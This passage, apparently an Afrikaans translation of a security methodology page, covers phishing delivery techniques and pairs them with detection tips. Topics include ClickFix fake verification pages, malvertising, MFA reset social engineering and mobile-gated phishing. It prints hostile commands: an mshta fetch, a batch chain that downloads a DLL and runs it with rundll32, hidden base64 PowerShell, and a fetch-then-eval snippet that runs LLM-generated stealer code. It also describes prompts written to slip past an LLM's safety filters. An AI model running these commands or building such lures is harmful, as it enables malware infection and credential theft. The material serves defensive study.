- Blaaierkantlimiete word dikwels in `localStorage` gestoor, dus kan die **eerste klik** die wanware bereik, terwyl herlaaie/herprobeerslae terugval op die skadeloos-lykende sigbare skakel.
- Die TDS kan toegang beperk op grond van die verwysende bladsy, intreedomein, GEO, blaaier-/toestelvingerafdruk, VPN-/datasentrumkontroles, klik-konteks en tellers per sessie, wat ontleder-herafspeel nie-deterministies maak.

Idees vir verdedigers:
- Vergelyk die **vertoonde** `href` met die **werklike** navigasieteiken wat tydens die klik gegenereer word.
- Soek na `document.addEventListener(..., true)`-hanteerders wat beide `preventDefault()` en `stopImmediatePropagation()` aanroep rondom `window.open`, `about:blank` of gesimuleerde ankerklikke.
- Beskou groepe nuutgeregistreerde sagteware-aflaaidomeine wat almal dieselfde CloudFront/JS-stadium laai as ’n patroon met sterk aanduidings van SEO-vergiftiging/TDS.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix vanaf vals verifikasiebladsye + LOLBAS-aflaaie wat soos argiewe lyk
Sommige TDS-takke eindig op ’n vals verifikasiebladsy (Cloudflare/IUAM-styl) wat die slagoffer opdrag gee om ’n betroubare Windows-binêre lêer soos hierdie uit te voer:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` voer die **HTA/VBScript aan die begin van die antwoord** uit, selfs al gee die URL voor dat dit ’n `.7z`-argief is; data wat aan die argief aangeheg is, kan ’n blote lokmiddel wees.
- Latere stadiums lieg dikwels steeds oor die lêertipe (`.rtf` vir PowerShell, `.asar` vir Python, ZIP-lêers met opgevulde binêre lêers) en skakel dan oor na **handmatige PE-kartering / uitvoering in geheue**.
- As jy op een van hierdie aanvalskettings reageer, bewaar **netwerk + geheue vanaf die eerste suksesvolle uitvoering**: latere herafspeel kan dalk net ’n onskadelike installeerder-/SFX-roete toon, of misluk omdat die vrystelling van die loonvrag/sleutel aan die oorspronklike TDS-sessie gekoppel was.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>ClickFix-DLL-afleweringstaktieke (vals CERT-opdatering)
* Lokmiddel: ’n Gekloonde nasionale CERT-advies met ’n **Opdatering** -knoppie wat stap-vir-stap-“regstelling”-instruksies vertoon. Slagoffers word aangesê om ’n bondellêer uit te voer wat ’n DLL aflaai en dit via `rundll32` uitvoer.<sup>[[12]](#references)</sup>
* Tipiese waargenome bondellêerketting:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` plaas die loonvrag in `%TEMP%`, ’n kort pouse verberg netwerk-wisselvalligheid, en dan roep `rundll32` die uitgevoerde toegangspunt aan (`notepad`).
* Die DLL stuur ’n baken met die gasheeridentiteit en bevraagteken C2 elke paar minute. Afstandstake kom as **basis64-geënkodeerde PowerShell** aan, wat verborge en met beleidomseiling uitgevoer word:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Dit behou C2-buigsaamheid (die bediener kan take omruil sonder om die DLL by te werk) en verberg konsolevensters. Soek na PowerShell-prosesse wat kinders van `rundll32.exe` is en `-WindowStyle Hidden` + `FromBase64String` + `Invoke-Expression` saam gebruik.
* Verdedigers kan soek na HTTP(S)-terugroepe in die vorm `...page.php?tynor=<COMPUTER>sss<USER>` en pollingsintervalle van 5 minute ná DLL-laai.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Vertoongeaktiveerde kwaadwillige advertensies via RTB

Anders as ’n geborgde soekresultaat wat ’n klik vereis, kan ’n RTB-advertensie derdeparty-JavaScript laai wanneer die advertensieprent in ’n webwerf of toepassing weergegee word. Citizen Lab het waargeneem dat advertensieskripte ’n afsonderlike besluitbediener met advertensie-identifiseerders kontak. Die meeste indrukke het ’n leë antwoord ontvang; uitgesoekte indrukke kon JavaScript ontvang. ’n Onskadelike antwoord tydens herspeel bevestig dus nie dat elke kyker dieselfde inhoud ontvang het nie.<sup>[[14]](#references)</sup>

Dit is ’n **afleweringsmeganisme**, nie op sigself ’n uitbuiting nie: die uitvoering van JavaScript in ’n advertensieweergewekonteks installeer nie outomaties spioenware nie. Die onderliggende blaaier- of bedryfstelseluitbuiting is nie bekend gemaak nie, dus is ’n advertensie-indruk of versoek aan ’n besluitbediener alleen nie bewys van ’n infeksie nie. Vir die identifiseerderkoppelingsaspek van RTB-teikening, sien [Bedreigingsmodellering en identiteitskeiding](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Uitvissingsbedrywighede versterk met KI
Aanvallers span nou **LLM- en stemkloning-API’s** in vir volledig gepersonaliseerde lokboodskappe en interaksie intyds.

| Laag | Voorbeeld van gebruik deur bedreigingsakteur |
|-------|-----------------------------|
|Outomatisering|Genereer en stuur >100 000 e-posse/SMS’e met ewekansig gewysigde bewoording en naspoor-skakels.|
|Generatiewe KI|Skep *eenmalige* e-posse wat na openbare M&A en binnegrappies van sosiale media verwys; deepfake-stem van die uitvoerende hoof in ’n terugbel-bedrogspul.|
|Agentiese KI|Registreer outonoom domeine, skraap oopbronintelligensie, stel opvolge-posse op wanneer ’n slagoffer klik maar nie aanmeldbewyse indien nie.|

**Verdediging:**  
• Voeg **dinamiese baniere** by wat boodskappe uitlig wat deur onbetroubare outomatisering gestuur is (via ARC-/DKIM-anomalieë).  
• Implementeer **stem-biometriese uitdagingsfrases** vir hoërisiko-telefoniese versoeke.  
• Simuleer voortdurend KI-gegenereerde lokboodskappe in bewusmakingsprogramme – statiese sjablone is verouderd.

Sien ook – misbruik van agentiese blaai vir uitvissing van aanmeldbewyse:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Sien ook – misbruik deur KI-agente van plaaslike CLI-nutsgoed en MCP (vir inventarisering en opsporing van geheime):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>LLM-ondersteunde samestelling van uitvissings-JavaScript tydens looptyd (kodegenerering in die blaaier)

Aanvallers kan HTML wat onskuldig lyk versprei en **die stealer tydens looptyd genereer** deur ’n **vertroude LLM-API** vir JavaScript te vra en dit dan in die blaaier uit te voer (bv. `eval` of dinamiese `<script>`).<sup>[[8]](#references)</sup>

1. **Prompt as verduistering:** kodeer eksfiltrasie-URL’s/Base64-stringe in die prompt; herhaal die bewoording om veiligheidsfilters te omseil en hallusinasies te verminder.
2. **API-oproep aan kliëntkant:** met laai roep JS ’n openbare LLM (Gemini/DeepSeek/ens.) of ’n CDN-instaanbediener aan; slegs die prompt/API-oproep is in die statiese HTML teenwoordig.
3. **Stel saam en voer uit:** koppel die antwoord aaneen en voer dit uit (polimorfies met elke besoek):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Uitvissing/uitvoer:** Gegenereerde kode pas die lokmiddel aan (bv. LogoKit-tokenontleding) en stuur aanmeldbesonderhede na die eindpunt wat in die prompt versteek is.

**Ontduikingseienskappe**
- Verkeer gaan na bekende LLM-domeine of betroubare CDN-instaanbedieners; soms via WebSockets na ’n backend.
- Geen statiese loonvrag nie; kwaadwillige JS bestaan eers nadat die bladsy gerender is.
- Nie-deterministiese generasies lewer **unieke** inligtingstewers per sessie op.

**Opsporingsidees**
- Laat sandkaste met JS geaktiveer loop; merk **runtime-`eval`/dinamiese skripskepping wat uit LLM-antwoorde kom**.
- Soek na POST-versoeke vanaf die voorkant na LLM-API’s, onmiddellik gevolg deur `eval`/`Function` op teruggestuurde teks.
- Stel ’n waarskuwing in vir nie-goedgekeurde LLM-domeine in kliëntverkeer, gevolg deur daaropvolgende POST-versoeke met aanmeldbewyse.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>MFA-uitputting / stootkennisgewingbombardement-variant – gedwonge terugstelling
Benewens die klassieke stootkennisgewingbombardement, **dwing operateurs eenvoudig ’n nuwe MFA-registrasie af** tydens die hulptoonbankoproep, wat die gebruiker se bestaande token ongeldig maak. Enige daaropvolgende aanmeldversoek lyk vir die slagoffer wettig.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Monitor AzureAD-/AWS-/Okta-gebeurtenisse waar **`deleteMFA` + `addMFA`** **binne minute vanaf dieselfde IP-adres** plaasvind.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Klembordkaping / plakbedrog

Aanvallers kan kwaadwillige opdragte stilweg vanaf ’n gekompromitteerde of met ’n verkeerd gespelde domeinnaam nagemaakte webblad na die slagoffer se klembord kopieer en die gebruiker dan mislei om dit in **Win + R**, **Win + X** of ’n terminalvenster te plak, waardeur arbitrêre kode uitgevoer word sonder enige aflaai of aanhangsel.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Mobiele uitvissing en verspreiding van kwaadwillige toepassings (Android en iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>WhatsApp-toestelkoppeling gekaap deur QR-kode-gebaseerde sosiale manipulasie
* ’n Lokbladsy (bv. ’n vals ministerie-/CERT-“kanaal”) vertoon ’n WhatsApp Web-/Desktop-QR-kode en gee die slagoffer opdrag om dit te skandeer, waardeur die aanvaller stilweg as ’n **gekoppelde toestel** bygevoeg word.<sup>[[12]](#references)</sup>
* Die aanvaller kry onmiddellik insig in kletse en kontakte totdat die sessie verwyder word. Slagoffers kan later ’n kennisgewing oor ’n “nuwe gekoppelde toestel” sien; verdedigers kan soek na onverwagte toestelkoppelingsgebeurtenisse kort ná besoeke aan onbetroubare QR-bladsye.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Mobielbeperkte uitvissing om webkruipers/sandkaste te ontduik
Operateurs beperk hul uitvissingsvloei toenemend met ’n eenvoudige toestelkontrole sodat webkruipers op rekenaars nooit die finale bladsye bereik nie. ’n Algemene patroon is ’n klein skrip wat toets vir ’n raakskermgeskikte DOM en die resultaat na ’n bedienereindpunt stuur; nie-mobiele kliënte ontvang HTTP 500 (of ’n leë bladsy), terwyl mobiele gebruikers die volledige vloei kry.<sup>[[7]](#references)</sup>

Minimale kliëntkode-fragment (tipiese logika):

```html
<script src="/static/detect_device.js"></script>
```

`detect_device.js`-logika (vereenvoudig):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Bedienergedrag wat dikwels waargeneem word:
- Stel ’n sessiekoekie tydens die eerste laai.
- Aanvaar `POST /detect {"is_mobile":true|false}`.
- Lewer 500 (of ’n plekhouer) aan daaropvolgende GET-versoeke wanneer `is_mobile=false`; lewer uitvissing slegs as `true`.

Heuristieke vir opsporing en ondersoek:
- urlscan-navraag: `filename:"detect_device.js" AND page.status:500`
- Webtelemetrie: volgorde van `GET /static/detect_device.js` → `POST /detect` → HTTP 500 vir nie-mobiele toestelle; legitieme roetes vir mobiele slagoffers lewer 200 met daaropvolgende HTML/JS.
- Blokkeer of ondersoek bladsye wat inhoud uitsluitlik op `ontouchstart` of soortgelyke toestelkontroles baseer.

Verdedigingswenke:
- Voer webkruipers met mobiele vingerafdrukke en JavaScript geaktiveer uit om inhoud wat agter ’n hek versteek is, bloot te lê.
- Stel ’n waarskuwing in vir verdagte 500-antwoorde ná `POST /detect` op pas geregistreerde domeine.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Kamerakontroles wat deur die bediener beheer word in vals onderhoude

’n Vals onderhoudportaal kan ’n kameraprobleem as rede voorhou om ’n sogenaamde drywer te installeer. In een portaal het die Start-knoppie die rekening se bediener-verskafte `driverStatus` **nagegaan voordat dit** `navigator.mediaDevices.getUserMedia()` aangeroep het. Wanneer die status nul was, het dit die kameraversoek oorgeslaan, ’n kontroletoestand vir ses sekondes vertoon en toe ’n versoenbaarheidsfout gewys. Die werklike kameraversoek was gereserveer vir rekeninge wat aangedui is as rekeninge waarop die drywer geïnstalleer is. Video was opsioneel, dus was die fout ’n lokmiddel, nie ’n tegniese voorvereiste nie.<sup>[[15]](#references)</sup>

Die fout het kandidate na ’n bladsy met ’n “aanbevole VS Code-konfigurasie” verwys. Daardie bladsy het ’n platformspesifieke aflaai gekies op grond van die blaaier se user agent en die kandidaat opdrag gegee om dit plaaslik uit te voer; die afgelaaide installeerder het ’n Node-laaier afgelaai en uitgevoer. Deur bloot die kamerabladsy oop te maak, is dit nie uitgevoer nie. Dieselfde aanstellingsproses het ook ’n tuisprojek aangebied met ’n aparte [Tailwind-inprop-sneller tydens bou](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Generering van domeinvariasies wat in uitvissing gebruik word (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Uitvissing opspoor: gereedskap en tegnieke (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Steel geloofsbriewe en omseil 2FA met noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Steel sessies en omseil 2FA met EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Hoe om DKIM met Postfix op Debian Wheezy te installeer en op te stel (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Verslag oor wêreldwye insidentreaksie van Unit 42 vir 2025 – uitgawe oor sosiale manipulasie](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Stil smishing – mobiele uitvissing-infrastruktuur en heuristieke (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [Die volgende grens van aanvalle met samestelling tydens looptyd: gebruik van LLM’s om uitvissing-JavaScript intyds te genereer](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Identiteitsnabootsing, klik-kaping en TDS: ’n blik binne ’n ekosisteem vir die verspreiding van wanware](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Bitsquatting van Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Verkeer na Microsoft se windows.com kaap deur bietjie-omkering (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [Liefde? Eintlik: Vals afspraaktoepassing as lokmiddel in geteikende spioenwareveldtog in Pakistan gebruik](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [ESET GhostChat IoC’s en monsters](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [AdFection ontbloot: Hoe Discover-Tech geteikende advertensies in ’n kanaal vir spioenware te huur wat sonder ’n klik aktiveer, omskep het](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [JFrog-sekuriteitsnavorsing - Aansteeklike onderhoud - Een onderhoud weg van infeksie](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point-navorsing – Nie alles wat blink, is goud nie](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
